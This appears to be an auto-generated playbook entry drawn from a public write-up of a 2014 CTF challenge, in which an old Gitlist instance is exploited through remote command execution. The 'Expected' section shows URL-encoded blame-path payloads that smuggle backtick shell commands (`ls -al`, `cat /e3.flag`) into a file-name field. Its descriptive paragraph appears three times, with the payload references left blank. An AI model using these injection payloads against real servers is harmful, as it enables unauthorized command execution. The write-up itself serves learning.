# D-CTF 2014: Exploit 300 – People say…

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-898279D30DD120E2`
> Repository: ctfs/write-ups-2014
> Original path: d-ctf-2014/exploit-300/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/d-ctf-2014/exploit-300/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** D CTF 2014
**Difficulty:** 

## Description

Taking the hint, we navigate to http://{target_ip}/gitlist/ which hosts a Gitlist instance. Older versions of Gitlist are vulnerable to remote command execution. Let’s try executing ls -al on the target server: It works! After some recon work, we find a file named e3.flag in the server root. Let’s view its contents using the following payload: The result is: This is the flag.

## Concept

Taking the hint, we navigate to http://{target_ip}/gitlist/ which hosts a Gitlist instance. Older versions of Gitlist are vulnerable to remote command execution. Let’s try executing ls -al on the target server: It works! After some recon work, we find a file named e3.flag in the server root. Let’s view its contents using the following payload: The result is: This is the flag.

## Objective

Reproduce the documented solution for D-CTF 2014: Exploit 300 – People say… and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up

## Tools

file, git

## Phases

### analysis: Write-up

Taking the hint, we navigate to http://{target_ip}/gitlist/ which hosts a Gitlist instance. Older versions of Gitlist are vulnerable to remote command execution. Let’s try executing ls -al on the target server: It works! After some recon work, we find a file named e3.flag in the server root. Let’s view its contents using the following payload: The result is: This is the flag.

**Expected:** http://{target_ip}/gitlist/redis/blame/unstable/README%22%22%60ls%20-al%60
...
http://{target_ip}/gitlist/redis/blame/unstable/README%22%22%60cat%20%2Fe3.flag%60
...
stupid psychopathic git.

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `d-ctf-2014/exploit-300/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/d-ctf-2014/exploit-300/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
